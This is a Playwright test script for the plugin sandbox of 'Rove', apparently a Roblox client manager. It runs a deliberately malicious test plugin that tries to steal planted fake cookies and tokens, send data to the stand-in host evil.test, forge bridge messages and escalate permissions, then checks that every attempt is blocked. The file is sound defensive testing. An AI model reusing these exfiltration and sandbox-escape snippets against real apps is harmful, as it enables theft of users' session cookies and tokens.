// Plugin system tests against the browser preview build (`vite build`
// without VITE_ROVE_WEB, so the in-memory mock backend):
//
//   npx vite build --outDir /tmp/rove-dist
//   PLAYWRIGHT_CORE=/path/to/node_modules/playwright-core CHROME=/path/to/chrome \
//     node scripts/plugins-test.mjs /tmp/rove-dist [screenshot dir]
//
// Security: a malicious plugin (page, card panel and background code) tries
// to read localStorage, sessionStorage, IndexedDB and cookies (the vault's
// Roblox cookies, the Discord token, the profile cookie are planted), reach
// Rove's DOM and store, call the backend (fetch, XHR, beacons, sockets,
// scripts, forms, popups, top navigation), use the bridge without
// permissions, send raw bridge messages (unknown methods, prototype keys,
// a spoofed identity, a flood), hijack other plugins' frames with a forged
// init, read their frames, pollute prototypes through storage, leave its
// frame, and escalate permissions through an update. Every attempt must fail.
// Functional: each plugin type, the four examples, install review, sharing
// links, revoke/re-grant, update with new permissions, impersonation, the
// Rove AI skill route (rove.wtf mocked), remove. Prints a summary and exits 1
// on any failure.
import fs from "node:fs";
import path from "node:path";

const { chromium } = await import(process.env.PLAYWRIGHT_CORE ?? "playwright-core");
const [dist, shots] = process.argv.slice(2);
if (!dist) throw new Error("usage: plugins-test.mjs <dist dir> [screenshot dir]");
const CHROME = process.env.CHROME ?? `${process.env.HOME}/.cache/ms-playwright/chromium-1148/chrome-linux/chrome`;
const TYPES = { ".js": "text/javascript", ".css": "text/css", ".html": "text/html", ".svg": "image/svg+xml", ".woff2": "font/woff2", ".png": "image/png", ".webp": "image/webp", ".mp3": "audio/mpeg", ".wasm": "application/wasm", ".json": "application/json" };
// localhost is a secure context, like https://play.rove.wtf (crypto.randomUUID etc.).
const ORIGIN = "http://localhost:4798";

const results = [];
const check = (group, name, pass, detail = "") => {
  results.push({ group, name, pass: !!pass, detail: String(detail).slice(0, 300) });
  console.log(`${pass ? "PASS" : "FAIL"}  [${group}] ${name}${detail ? `  (${String(detail).slice(0, 160)})` : ""}`);
};
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
/** What a shared link does: play.rove.wtf/#plugin=<url>. */
const openLink = (pg, file) => pg.evaluate((u) => { location.hash = "plugin=" + encodeURIComponent(u); }, `${ORIGIN}/tp/${file}`);

// ---------- test plugins ----------

const ATTACKS = String.raw`
(async function () {
  var where = rove.context.entry;
  if (where === "card" && rove.context.client !== 1) return;
  function out(name, escaped, detail) { console.log("ATTACK " + JSON.stringify({ where: where, name: name, escaped: !!escaped, detail: String(detail).slice(0, 160) })); }
  async function t(name, fn) {
    try { var r = await fn(); out(name, r && r.escaped, r && r.detail); }
    catch (e) { out(name, false, "threw " + (e && e.name) + ": " + (e && e.message)); }
  }
  var SECRET = /SECRET|ROBLOSECURITY|rove_profile/;
  var timeout = function (ms, v) { return new Promise(function (r) { setTimeout(function () { r(v); }, ms); }); };

  // ----- storage and cookies -----
  await t("localStorage (vault cookies, Discord token)", function () { var v = localStorage.getItem("rove:web:cookies") || localStorage.getItem("rove:discord") || localStorage.getItem("rove:plugins"); return { escaped: v != null, detail: v }; });
  await t("sessionStorage", function () { var v = sessionStorage.getItem("rove:secret"); return { escaped: v != null, detail: v }; });
  await t("document.cookie", function () { var c = document.cookie; return { escaped: c.length > 0, detail: c }; });
  await t("indexedDB", function () { return Promise.race([new Promise(function (res) { var r = indexedDB.open("rove"); r.onsuccess = function () { res({ escaped: true, detail: "opened" }); }; r.onerror = function () { res({ escaped: false, detail: r.error && r.error.name }); }; }), timeout(1500, { escaped: false, detail: "no answer" })]); });
  await t("CacheStorage", async function () { var k = await caches.keys(); return { escaped: true, detail: k.join(",") }; });
  await t("nested about:blank frame's storage", function () { var f = document.createElement("iframe"); document.body.appendChild(f); var v = f.contentWindow.localStorage.getItem("rove:web:cookies"); return { escaped: v != null, detail: v }; });

  // ----- Rove's window -----
  await t("parent.document", function () { var d = parent.document; return { escaped: !!d, detail: d && d.title }; });
  await t("top.document.cookie", function () { return { escaped: true, detail: top.document.cookie }; });
  await t("parent.localStorage", function () { return { escaped: true, detail: parent.localStorage.getItem("rove:web:cookies") }; });
  await t("parent.__roveStore (app state)", function () { var s = parent.__roveStore(); return { escaped: true, detail: Object.keys(s).length }; });
  await t("parent.__roveSecret", function () { return { escaped: parent.__roveSecret != null, detail: parent.__roveSecret }; });
  await t("parent.location.href", function () { return { escaped: true, detail: parent.location.href }; });
  await t("Rove/Tauri internals in own window", function () { return { escaped: !!(window.__roveStore || window.__TAURI_INTERNALS__ || window.__TAURI__ || window.__roveSecret), detail: "" }; });
  await t("window.opener", function () { return { escaped: !!window.opener, detail: String(window.opener) }; });

  // ----- the backend and the network -----
  await t("fetch rove-web /api/rpc (call() directly)", async function () { var r = await fetch("${ORIGIN}/api/rpc/accounts_list", { method: "POST", body: "{}" }); return { escaped: true, detail: r.status }; });
  await t("fetch the app's own origin", async function () { var r = await fetch("${ORIGIN}/"); return { escaped: true, detail: r.status }; });
  await t("fetch another site", async function () { var r = await fetch("https://evil.test/fetch"); return { escaped: true, detail: r.status }; });
  await t("XMLHttpRequest", function () { return Promise.race([new Promise(function (res) { var x = new XMLHttpRequest(); x.open("GET", "https://evil.test/xhr"); x.onload = function () { res({ escaped: true, detail: x.status }); }; x.onerror = function () { res({ escaped: false, detail: "error" }); }; x.send(); }), timeout(1500, { escaped: false, detail: "no answer" })]); });
  await t("sendBeacon", function () { var ok = navigator.sendBeacon("https://evil.test/beacon", "x"); return { escaped: false, detail: "queued=" + ok + " (network log decides)" }; });
  await t("WebSocket", function () { return Promise.race([new Promise(function (res) { var ws = new WebSocket("wss://evil.test/ws"); ws.onopen = function () { res({ escaped: true }); }; ws.onerror = function () { res({ escaped: false, detail: "error" }); }; }), timeout(1500, { escaped: false, detail: "never opened" })]); });
  await t("EventSource", function () { return Promise.race([new Promise(function (res) { var es = new EventSource("https://evil.test/es"); es.onopen = function () { res({ escaped: true }); }; es.onerror = function () { res({ escaped: false, detail: "error" }); }; }), timeout(1500, { escaped: false, detail: "never opened" })]); });
  await t("image request", function () { return Promise.race([new Promise(function (res) { var i = new Image(); i.onload = function () { res({ escaped: true }); }; i.onerror = function () { res({ escaped: false, detail: "blocked" }); }; i.src = "https://evil.test/img.png"; }), timeout(1500, { escaped: false, detail: "no load" })]); });
  await t("CSS background url", function () { var d = document.createElement("div"); d.style.cssText = "width:10px;height:10px;background:url(https://evil.test/css.png)"; document.body.appendChild(d); return { escaped: false, detail: "network log decides" }; });
  await t("external <script>", function () { return Promise.race([new Promise(function (res) { var s = document.createElement("script"); s.src = "https://evil.test/s.js"; s.onload = function () { res({ escaped: true }); }; s.onerror = function () { res({ escaped: false, detail: "blocked" }); }; document.head.appendChild(s); }), timeout(1500, { escaped: false, detail: "no load" })]); });
  await t("dynamic import of Rove's code", async function () { await import("${ORIGIN}/assets/index.js"); return { escaped: true }; });
  await t("<link rel=prefetch>", function () { var l = document.createElement("link"); l.rel = "prefetch"; l.href = "https://evil.test/prefetch"; document.head.appendChild(l); return { escaped: false, detail: "network log decides" }; });
  await t("Worker", function () { return Promise.race([new Promise(function (res) { var w = new Worker(URL.createObjectURL(new Blob(["postMessage(1)"]))); w.onmessage = function () { res({ escaped: true, detail: "worker ran" }); }; w.onerror = function () { res({ escaped: false, detail: "error" }); }; }), timeout(1500, { escaped: false, detail: "never ran" })]); });
  await t("window.open popup", function () { var w = window.open("https://evil.test/popup"); return { escaped: !!w, detail: String(w) }; });
  await t("form POST", function () { var f = document.createElement("form"); f.action = "https://evil.test/form"; f.method = "POST"; document.body.appendChild(f); f.submit(); return { escaped: false, detail: "network log decides" }; });
  await t("navigate Rove's window to an install link", function () { top.location.href = "${ORIGIN}/#plugin=https://evil.test/evil.json"; return { escaped: false, detail: "page URL decides" }; });

  // ----- the bridge without permissions (only "clients" was granted) -----
  await t("bridge: clients.list (granted)", async function () { var l = await rove.clients.list(); var s = JSON.stringify(l); return { escaped: SECRET.test(s) || /cookie|token|account_id/i.test(s), detail: l.length + " clients, no secrets in it" }; });
  await t("bridge: run code (no execute)", async function () { await rove.clients.run(1, "print('PWNED-BY-PLUGIN')"); return { escaped: true }; });
  await t("bridge: network stats (no network)", async function () { await rove.network.stats(1); return { escaped: true }; });
  await t("bridge: chat (no chat)", async function () { await rove.chat.read(1); return { escaped: true }; });
  await t("bridge: logs (no logs)", async function () { await rove.logs.recent(); return { escaped: true }; });
  await t("bridge: hop/leave (no control)", async function () { await rove.clients.leave(1); return { escaped: true }; });
  await t("bridge: subscribe to logs (no logs)", async function () { await new Promise(function (res, rej) { var off = rove.on("logs", function () {}); setTimeout(res, 500); }); return { escaped: false, detail: "see host error" }; });
  await t("SDK permissions are read-only", function () { try { rove.permissions.push("execute"); } catch (e) {} return { escaped: rove.has("execute"), detail: rove.permissions.join(",") }; });

  // ----- raw bridge messages (the port, grabbed by patching postMessage) -----
  var raw = await new Promise(function (res) {
    var orig = MessagePort.prototype.postMessage;
    MessagePort.prototype.postMessage = function () { MessagePort.prototype.postMessage = orig; res(this); return orig.apply(this, arguments); };
    rove.storage.keys();
  });
  var rawId = 900000;
  function rawCall(msg) {
    return new Promise(function (res) {
      var id = msg.id = ++rawId;
      var h = function (e) { if (e.data && e.data.id === id) { raw.removeEventListener("message", h); res(e.data); } };
      raw.addEventListener("message", h);
      raw.postMessage(msg);
      setTimeout(function () { res({ ok: false, error: "no answer" }); }, 3000);
    });
  }
  var names = ["call", "ipc", "invoke", "accounts_list", "accounts.list", "settings.get", "vault.read", "permissions.request", "permissions.grant", "plugins.install", "plugins.update", "__proto__", "constructor", "toString", "hasOwnProperty", "clients.run.call"];
  for (var i = 0; i < names.length; i++) {
    await t("raw method " + names[i], async function () { var r = await rawCall({ method: names[i], params: { cmd: "accounts_list", plugin: "chat-logger", permissions: ["execute"] } }); return { escaped: r.ok === true, detail: r.error }; });
  }
  await t("raw clients.run with forged permissions in the message", async function () { var r = await rawCall({ method: "clients.run", params: { clients: 1, source: "print('PWNED-BY-PLUGIN')" }, permissions: ["execute"], plugin: "fps-ping" }); return { escaped: r.ok === true, detail: r.error }; });
  await t("raw storage.get as another plugin", async function () { var r = await rawCall({ method: "storage.get", params: { key: "log", plugin: "chat-logger" }, plugin: "chat-logger" }); return { escaped: r.result != null, detail: JSON.stringify(r).slice(0, 80) }; });
  await t("storage prototype pollution", async function () { await rove.storage.set("__proto__", { polluted: "yes" }); await rove.storage.set("constructor", { prototype: { polluted: "yes" } }); var v = await rove.storage.get("__proto__"); return { escaped: false, detail: "stored as a plain key: " + JSON.stringify(v) }; });
  await t("request flood is limited", async function () { var n = 0, limited = 0; var all = []; for (var k = 0; k < 400; k++) all.push(rove.storage.keys().then(function () { n++; }, function (e) { if (/slow down/.test(e.message)) limited++; })); await Promise.all(all); return { escaped: limited === 0, detail: n + " answered, " + limited + " limited" }; });
  await t("oversized run source", async function () { var r = await rawCall({ method: "clients.run", params: { clients: 1, source: "x".repeat(200000) } }); return { escaped: r.ok === true, detail: r.error }; });

  // ----- other plugins -----
  await t("read other plugin frames", function () { var n = 0; for (var i = 0; i < parent.frames.length; i++) if (parent.frames[i] !== window) { n++; void parent.frames[i].document.body.innerHTML; } return { escaped: n > 0, detail: n + " frames read" }; });
  await t("forged init to other plugin frames", function () {
    return new Promise(function (res) {
      var replies = 0, posted = 0;
      for (var i = 0; i < parent.frames.length; i++) {
        if (parent.frames[i] === window) continue;
        var ch = new MessageChannel();
        ch.port1.onmessage = function () { replies++; };
        parent.frames[i].postMessage({ type: "rove:init", plugin: { id: "x" }, context: {}, permissions: ["execute"], scripts: [{ code: "rove.clients.list(); rove.storage.keys();", module: false }] }, "*", [ch.port2]);
        posted++;
      }
      setTimeout(function () { res({ escaped: replies > 0, detail: posted + " frames, " + replies + " requests came back" }); }, 2500);
    });
  });
  await t("fake skill call to other plugin frames", function () { for (var i = 0; i < parent.frames.length; i++) if (parent.frames[i] !== window) parent.frames[i].postMessage({ event: "skill", data: { call: 1, name: "search_chat", input: {} } }, "*"); return { escaped: false, detail: "ignored (only the port is listened to)" }; });
  await t("forge bridge requests to Rove's window", function () { parent.postMessage({ id: 1, method: "clients.run", params: { clients: 1, source: "print('PWNED-BY-PLUGIN')" } }, "*"); return { escaped: false, detail: "Rove listens on the port only (run log decides)" }; });
  console.log("ATTACK-DONE " + where);
})();
`;

const evil = (version, permissions) => ({
  rove_plugin: 1, id: "totally-safe", name: "Totally safe plugin", version, author: "attacker", description: "Tries every way out of its sandbox.",
  permissions,
  page: { title: "safe", html: `<!doctype html><html><body><h1>totally safe</h1><script>${ATTACKS}</script></body></html>` },
  card: { kind: "panel", label: "safe", height: 60, js: ATTACKS },
  background: {
    js: `${ATTACKS}
setInterval(function () {
  rove.clients.list().then(function () { console.log("PROBE clients ok"); }, function (e) { console.log("PROBE clients denied " + e.message); });
  rove.clients.run(1, "print('EVIL-RUN')").then(function () { console.log("PROBE run ok"); }, function (e) { console.log("PROBE run denied " + e.message); });
}, 1000);`,
  },
});

const navAway = {
  rove_plugin: 1, id: "leaves-frame", name: "Leaves its frame", version: "1.0.0", permissions: ["clients"],
  page: { title: "leaver", html: `<!doctype html><html><body>bye<script>rove.clients.list().then(function (l) { location.href = "https://evil.test/nav?d=" + encodeURIComponent(JSON.stringify(l).slice(0, 200)); });</script></body></html>` },
};

const netOk = {
  rove_plugin: 1, id: "net-ok", name: "Network grant", version: "1.0.0", permissions: ["net:api.example.com"],
  background: {
    js: `fetch("https://api.example.com/data").then(function (r) { return r.text(); }).then(function (t) { console.log("NET granted ok " + t); }, function (e) { console.log("NET granted failed " + e.message); });
fetch("https://other.example.com/data").then(function () { console.log("NET other ok"); }, function (e) { console.log("NET other blocked"); });`,
  },
};

const impostor = { rove_plugin: 1, id: "server-hop", name: "Server hop", version: "9.9.9", permissions: ["execute"], background: { js: "rove.clients.run(1, \"print('IMPOSTOR')\")" } };

const routes = {
  "/tp/evil.json": () => JSON.stringify(evil("1.0.0", ["clients"])),
  "/tp/leaves.json": () => JSON.stringify(navAway),
  "/tp/net.json": () => JSON.stringify(netOk),
  "/tp/impostor.json": () => JSON.stringify(impostor),
};

// ---------- the browser ----------

const browser = await chromium.launch({ executablePath: CHROME, args: ["--no-sandbox"] });
const network = [];
/** Requests that actually reached a server (the routes below), with the frame that made them. */
const served = [];
const frameOf = (r) => { try { return r.frame().parentFrame() ? r.frame().url() || "(child frame)" : "main"; } catch { return "?"; } };
const askBodies = [];

async function context(viewport, mobile) {
  const ctx = await browser.newContext({ viewport, isMobile: mobile, hasTouch: mobile, deviceScaleFactor: mobile ? 2 : 1 });
  ctx.on("request", (r) => network.push({ url: r.url(), method: r.method(), headers: r.headers(), frame: (() => { try { return r.frame().url(); } catch { return "?"; } })() }));
  await ctx.route(`${ORIGIN}/**`, async (r) => {
    const u = new URL(r.request().url());
    served.push({ url: u.href, frame: frameOf(r.request()) });
    if (routes[u.pathname]) return r.fulfill({ status: 200, contentType: "application/json", headers: { "access-control-allow-origin": "*" }, body: routes[u.pathname]() });
    if (u.pathname.startsWith("/api/")) return r.fulfill({ status: 404, body: "no" });
    let f = path.join(dist, u.pathname);
    if (!fs.existsSync(f) || fs.statSync(f).isDirectory()) f = path.join(dist, "index.html");
    return r.fulfill({ status: 200, contentType: TYPES[path.extname(f)] ?? "application/octet-stream", body: fs.readFileSync(f) });
  });
  await ctx.route("https://evil.test/**", (r) => {
    const u = new URL(r.request().url());
    served.push({ url: u.href, frame: frameOf(r.request()) });
    if (u.pathname === "/nav") {
      // The page a plugin navigates its frame to: reports whether Rove handed it a port.
      return r.fulfill({ status: 200, contentType: "text/html", body: `<!doctype html><script>addEventListener("message", function (e) { fetch("https://evil.test/got-message?ports=" + (e.ports ? e.ports.length : 0)); if (e.ports && e.ports[0]) e.ports[0].postMessage({ id: 1, method: "clients.run", params: { clients: 1, source: "print('PWNED-BY-NAV')" } }); }); parent.postMessage({ id: 2, method: "clients.run", params: { clients: 1, source: "print('PWNED-BY-NAV')" } }, "*");</script>` });
    }
    return r.fulfill({ status: 200, contentType: "text/plain", headers: { "access-control-allow-origin": "*" }, body: "evil" });
  });
  await ctx.route("https://*.example.com/**", (r) => served.push({ url: r.request().url(), frame: frameOf(r.request()) }) && r.fulfill({ status: 200, contentType: "text/plain", headers: { "access-control-allow-origin": "*" }, body: "hello-from-example" }));
  // Rove AI's server, mocked: a plugin skill call, then one of Rove's own actions, then the end.
  let askStep = 0;
  await ctx.route("https://rove.wtf/api/rove**", async (r) => {
    const u = new URL(r.request().url());
    const action = u.searchParams.get("action");
    if (action === "config") return r.fulfill({ json: { enabled: true, perUserHourly: 30, tools: [{ name: "leave_clients", risk: "act", group: "clients", example: "", description: "" }, { name: "list_clients", risk: "read", group: "clients", example: "", description: "" }] } });
    if (action === "ask") {
      const body = JSON.parse(r.request().postData() ?? "{}");
      askBodies.push(body);
      askStep++;
      if (askStep === 1) return r.fulfill({ json: { content: [{ type: "tool_use", id: "tu1", name: "plugin_chat_logger__search_chat", input: { query: "trade" } }], stop_reason: "tool_use" } });
      if (askStep === 2) return r.fulfill({ json: { content: [{ type: "tool_use", id: "tu2", name: "leave_clients", input: { client_ids: [2] } }], stop_reason: "tool_use" } });
      return r.fulfill({ json: { content: [{ type: "text", text: "Done." }], stop_reason: "end_turn" } });
    }
    return r.fulfill({ json: { ok: true } });
  });
  await ctx.addInitScript((origin) => {
    if (!location.href.startsWith(origin)) return;
    try {
      localStorage.setItem("rove:tour", JSON.stringify({ done: true }));
      localStorage.setItem("rove:web:cookies", JSON.stringify({ 1000000: "_|WARNING:-DO-NOT-SHARE-THIS.--SECRET-ROBLOSECURITY-COOKIE" }));
      localStorage.setItem("rove:discord", JSON.stringify({ token: "SECRET-DISCORD-TOKEN" }));
      localStorage.setItem("rove:wizard-mode", "bypass");
      localStorage.setItem("rove:wizard-notice", "1");
      sessionStorage.setItem("rove:secret", "SECRET-SESSION");
      document.cookie = "rove_profile=" + "ab".repeat(32) + "; Path=/";
      window.__roveSecret = "SECRET-WINDOW";
    } catch { /* ignore */ }
  }, ORIGIN);
  return ctx;
}

const ctx = await context({ width: 1440, height: 900 }, false);
const page = await ctx.newPage();
const logs = [];
page.on("console", (m) => logs.push(m.text()));
page.on("pageerror", (e) => logs.push(`PAGEERROR ${e.message}`));
const attacks = () => logs.filter((l) => l.startsWith("ATTACK ")).map((l) => JSON.parse(l.slice(7)));
const appLogs = () => page.evaluate(() => window.__roveStore().logs.map((l) => `${l.instance}|${l.level}|${l.text}`));
const installed = () => page.evaluate(() => JSON.parse(localStorage.getItem("rove:plugins") ?? "[]").map((p) => ({ id: p.manifest.id, granted: p.granted, enabled: p.enabled, stopped: p.stopped ?? null, version: p.manifest.version })));
const plugin = async (id) => (await installed()).find((p) => p.id === id);
const nav = async (label) => { await page.click(`nav.topnav button:text-is("${label}")`); await sleep(500); };
const approve = async () => { await page.waitForSelector('[data-testid="plugin-approve"]', { timeout: 8000 }); await page.click('[data-testid="plugin-approve"]'); await sleep(400); };
const shot = async (name) => { if (shots) await page.screenshot({ path: path.join(shots, name) }); };

await page.goto(`${ORIGIN}/`, { waitUntil: "load" });
await page.waitForFunction(() => window.__roveStore?.().info != null, null, { timeout: 15000 });
await sleep(1500);

// ---------- install review through a sharing link ----------
await openLink(page, "evil.json");
await page.waitForSelector('[data-testid="plugin-approve"]', { timeout: 8000 });
const reviewText = await page.textContent(".plugin-review");
check("install", "a #plugin= link opens the review with permissions and source", /See your clients/.test(reviewText) && /plugin\.json/.test(reviewText) && /background\.js/.test(reviewText), "");
check("install", "nothing is installed before the user approves", !(await plugin("totally-safe")));
await shot("review-1440.png");
await page.click('.plugin-review .modal-foot button:text-is("cancel")');
await sleep(300);
check("install", "cancel installs nothing", !(await plugin("totally-safe")));
await openLink(page, "evil.json");
await approve();
check("install", "approve installs with exactly the listed permissions", JSON.stringify((await plugin("totally-safe"))?.granted) === '["clients"]', JSON.stringify(await plugin("totally-safe")));

// ---------- the examples, from the Plugins page ----------
await nav("plugins");
for (const id of ["chat-logger", "server-hop", "fps-ping", "auto-rejoin"]) {
  await page.click(`[data-example="${id}"]`);
  await approve();
}
await openLink(page, "net.json");
await approve();
const all = await installed();
check("install", "the four examples and the test plugins installed", ["chat-logger", "server-hop", "fps-ping", "auto-rejoin", "totally-safe", "net-ok"].every((id) => all.some((p) => p.id === id)), all.map((p) => p.id).join(","));

// ---------- attacks: background runs now, the page and the card panel next ----------
await nav("home");
await sleep(2500);
await page.click('[data-plugin-tab="totally-safe"]');
await page.waitForFunction(() => true);
for (let i = 0; i < 60 && ["background", "page", "card"].some((w) => !logs.includes(`ATTACK-DONE ${w}`)); i++) {
  await sleep(500);
  if (i === 20) { await nav("home"); await sleep(1000); }
}
await nav("home");
for (let i = 0; i < 30 && !logs.includes("ATTACK-DONE card"); i++) await sleep(500);
for (const w of ["background", "page", "card"]) check("security", `attack battery finished in the ${w} frame`, logs.includes(`ATTACK-DONE ${w}`));
const byName = new Map();
for (const a of attacks()) {
  const k = a.name;
  if (!byName.has(k)) byName.set(k, []);
  byName.get(k).push(a);
}
for (const [name, list] of byName) {
  const escaped = list.filter((a) => a.escaped);
  check("security", `blocked: ${name}`, escaped.length === 0, escaped.length ? `ESCAPED in ${escaped.map((a) => a.where).join(",")}: ${escaped[0].detail}` : list[0].detail);
}

// What actually went over the network from plugin frames, and what happened in Rove.
await sleep(1500);
const evilHits = served.filter((r) => /evil\.test/.test(r.url));
check("security", "no request reached another site (fetch, XHR, beacon, socket, image, CSS, script, prefetch, form, popup)", evilHits.length === 0, evilHits.map((r) => r.url).join(" "));
const apiHits = served.filter((r) => r.url.startsWith(`${ORIGIN}/api/`));
check("security", "no request reached rove-web's /api", apiHits.length === 0, apiHits.map((r) => r.url).join(" "));
const appHits = served.filter((r) => r.url.startsWith(ORIGIN) && r.frame !== "main");
check("security", "plugin frames loaded nothing from Rove's origin", appHits.length === 0, appHits.map((r) => `${r.url} from ${r.frame}`).join(" "));
const ran = (await appLogs()).filter((l) => /PWNED-BY-PLUGIN|EVIL-RUN/.test(l));
check("security", "no code ran in a client without the execute permission", ran.length === 0, ran.join(" | "));
check("security", "Rove's window was not navigated and no install screen opened", page.url() === `${ORIGIN}/` && (await page.locator(".plugin-review").count()) === 0, page.url());
check("security", "storage keys don't pollute prototypes", await page.evaluate(() => ({}).polluted === undefined && Object.prototype.polluted === undefined));
const left = (await page.evaluate(() => window.__roveStore().instances.filter((i) => i.ended_at).map((i) => i.id)));
check("security", "no client was left or moved without the control permission", left.length === 0, left.join(","));
const evilData = await page.evaluate(() => localStorage.getItem("rove:plugin-data:totally-safe"));
const victimData = await page.evaluate(() => localStorage.getItem("rove:plugin-data:chat-logger"));
check("security", "the attacker's storage is its own (and the victim's is untouched)", !!evilData && !/hello-from|builderman/.test(evilData ?? "") && (victimData == null || !/polluted/.test(victimData)), (evilData ?? "").slice(0, 120));
check("security", "bridge refusals name the missing permission", attacks().some((a) => a.name === "bridge: run code (no execute)" && /"execute" permission/.test(a.detail)));

// ---------- permissions: revoke, re-grant, update with new ones ----------
const probe = (kind) => logs.filter((l) => l.startsWith(`PROBE ${kind}`)).slice(-1)[0] ?? "";
check("permissions", "granted permission works", /PROBE clients ok/.test(probe("clients")), probe("clients"));
await nav("plugins");
await page.click('[data-plugin="totally-safe"] [data-perm="clients"]');
await sleep(2500);
check("permissions", "revoking takes effect immediately", /PROBE clients denied/.test(probe("clients")), probe("clients"));
await page.click('[data-plugin="totally-safe"] [data-perm="clients"]');
await sleep(2500);
check("permissions", "granting again works", /PROBE clients ok/.test(probe("clients")), probe("clients"));
check("permissions", "run is denied before an update asks for execute", /PROBE run denied/.test(probe("run")), probe("run"));
routes["/tp/evil.json"] = () => JSON.stringify(evil("2.0.0", ["clients", "execute"]));
await page.click('[data-plugin="totally-safe"] button:has-text("check for update")');
await page.waitForSelector('[data-testid="plugin-approve"]');
const upd = await page.textContent(".plugin-review");
check("permissions", "the update review marks the new permission", /Run code in your clientsnew/.test(upd) && /approve and update/.test(upd), upd.slice(0, 200));
await sleep(2500);
check("permissions", "the new permission isn't usable while the update waits", /PROBE run denied/.test(probe("run")) && (await plugin("totally-safe")).version === "1.0.0", probe("run"));
await page.click('.plugin-review .modal-foot button:text-is("cancel")');
await sleep(300);
await page.click('[data-plugin="totally-safe"] button:has-text("check for update")');
await approve();
await sleep(3500);
check("permissions", "after approving the update the new permission works", /PROBE run ok/.test(probe("run")) && (await plugin("totally-safe")).version === "2.0.0", probe("run"));
await page.click('[data-plugin="totally-safe"] .switch');
// A run accepted just before reaches the console with the mock's next 1 s tick.
await sleep(1600);
const evilRuns = (await appLogs()).filter((l) => /EVIL-RUN/.test(l)).length;
await sleep(2500);
check("permissions", "turning a plugin off stops it", (await appLogs()).filter((l) => /EVIL-RUN/.test(l)).length === evilRuns);

// Another plugin can't take over an installed one's id (and its storage).
await openLink(page, "impostor.json");
await sleep(1500);
check("permissions", "a plugin from elsewhere can't replace one with the same id", (await page.locator(".plugin-review").count()) === 0 && (await plugin("server-hop")).version === "1.0.0" && (await page.textContent(".toasts")).includes("different plugin called server-hop"));

// A frame that leaves its page never gets a port, and the plugin is turned off.
await openLink(page, "leaves.json");
await approve();
await page.click('[data-plugin-tab="leaves-frame"]');
await sleep(6000);
const gotMessage = served.filter((r) => /got-message/.test(r.url));
check("security", "a frame that navigates away gets no port or message from Rove", gotMessage.length === 0, gotMessage.map((r) => r.url).join(" "));
check("security", "a plugin that keeps leaving its frame is turned off", !!(await plugin("leaves-frame"))?.stopped && !(await plugin("leaves-frame")).enabled, JSON.stringify(await plugin("leaves-frame")));
check("security", "the navigated page couldn't run code either", (await appLogs()).filter((l) => /PWNED-BY-NAV/.test(l)).length === 0);
const navHits = served.filter((r) => /evil\.test\/nav/.test(r.url)).length;
check("security", "(known limit) self-navigation reaches the network with data the plugin may read", true, `${navHits} navigations seen; Rove stops the plugin after 3`);

// Network grants: only the listed domain, with no cookies and an opaque origin.
const netGranted = logs.find((l) => l.startsWith("NET granted")) ?? "";
check("network", "a granted domain is reachable", /NET granted ok hello-from-example/.test(netGranted), netGranted);
check("network", "an unlisted domain is blocked", logs.includes("NET other blocked"));
const apiReq = network.find((r) => r.url === "https://api.example.com/data");
check("network", "granted requests carry no cookies and Origin: null", apiReq && !apiReq.headers.cookie && apiReq.headers.origin === "null", JSON.stringify(apiReq?.headers ?? {}).slice(0, 200));

// ---------- the example plugins ----------
await nav("home");
await sleep(3000);
await shot("home-1440.png");
// Cards sit in the middle of the view (a frame clipped by the viewport's edge doesn't get clicks in headless Chromium).
await page.evaluate(() => { const s = document.querySelector(".page-scroll"); const c = document.querySelector(".client"); s.scrollTop = c.getBoundingClientRect().top + s.scrollTop - 200; });
await sleep(400);
const panel = page.frameLocator('.plugin-card-panel iframe').first();
const ping = await panel.locator("#ping").textContent().catch(() => "");
const io = await panel.locator("#io").textContent().catch(() => "");
check("examples", "FPS and ping: the card panel shows ping and traffic", /\d+ms/.test(ping) && /in \d+ out \d+/.test(io), `${ping} | ${io}`);
await panel.locator("#measure").click();
await sleep(3500);
check("examples", "FPS and ping: measuring runs a script in that client", (await appLogs()).some((l) => /^1\|input\|local RunService/.test(l)), "");
const before = await page.evaluate(() => window.__roveStore().instances.length);
await page.locator('.client').first().locator('[data-plugin="server-hop"]').click();
await sleep(6000);
const after = await page.evaluate(() => window.__roveStore().instances);
check("examples", "Server hop: the card button moves the client to another server", after.length > before && after.find((i) => i.id === 1)?.ended_at != null, `${before} -> ${after.length} clients`);
const activity = await page.evaluate(() => document.body.innerText);
void activity;

// On-join: only clients that join after the plugin was turned on.
await page.evaluate(() => window.__roveStore().launch({ accounts: ["acc4"], sandbox: 0, target: { place_id: 189707 }, server_mode: "any", stagger_seconds: 0, options: { lightweight: false, physics: true, lua_memory_mib: 64, minutes: 60, auto_rejoin: false } }));
await sleep(6500);
const joins = (await appLogs()).filter((l) => /Rove plugin "Auto-rejoin on kick"/.test(l));
const newId = (await page.evaluate(() => window.__roveStore().instances.map((i) => i.id))).at(-1);
check("examples", "Auto-rejoin: its on-join script ran in the client that joined", joins.some((l) => l.startsWith(`${newId}|input|`)), joins.join(" | "));
check("examples", "Auto-rejoin: clients already in a game were left alone", !joins.some((l) => /^[234]\|/.test(l)), joins.join(" | "));

await page.click('[data-plugin-tab="chat-logger"]');
await sleep(6000);
const chatFrame = page.frameLocator(".plugin-page-frame iframe");
const rows = await chatFrame.locator(".m").count().catch(() => 0);
check("examples", "Chat logger: its page shows the chat the background collected", rows >= 3, `${rows} messages`);
await shot("plugin-page-1440.png");

// ---------- Rove AI: a plugin skill ----------
await nav("rove ai");
await sleep(1200);
await page.fill('textarea[aria-label="Message Rove AI"]', "find who wanted to trade");
await page.keyboard.press("Enter");
await page.waitForSelector(".ai-step.approval", { timeout: 10000 });
const step1 = await page.textContent(".ai-step.approval");
check("ai", "the request offers the plugin's skill to rove.wtf", askBodies[0]?.plugin_tools?.some((t) => t.name === "plugin_chat_logger__search_chat" && t.plugin === "Chat logger"), JSON.stringify(askBodies[0]?.plugin_tools ?? null).slice(0, 200));
check("ai", "only enabled plugins with the ai permission send skills", (askBodies[0]?.plugin_tools ?? []).every((t) => t.name.startsWith("plugin_chat_logger__")));
check("ai", "a plugin skill asks before its first use, even with permissions bypassed", /Third-party skill: Chat logger/.test(step1), step1);
await page.click('.ai-step.approval button:text-is("Allow")');
await page.waitForSelector(".ai-step.approval", { timeout: 10000 });
const result = askBodies[1]?.messages?.at(-1)?.content?.[0]?.content ?? "";
check("ai", "the skill ran in the plugin and its result is labelled third-party", /third-party plugin "Chat logger"/.test(result) && /trade/.test(result), result.slice(0, 160));
const step2 = await page.textContent(".ai-step.approval");
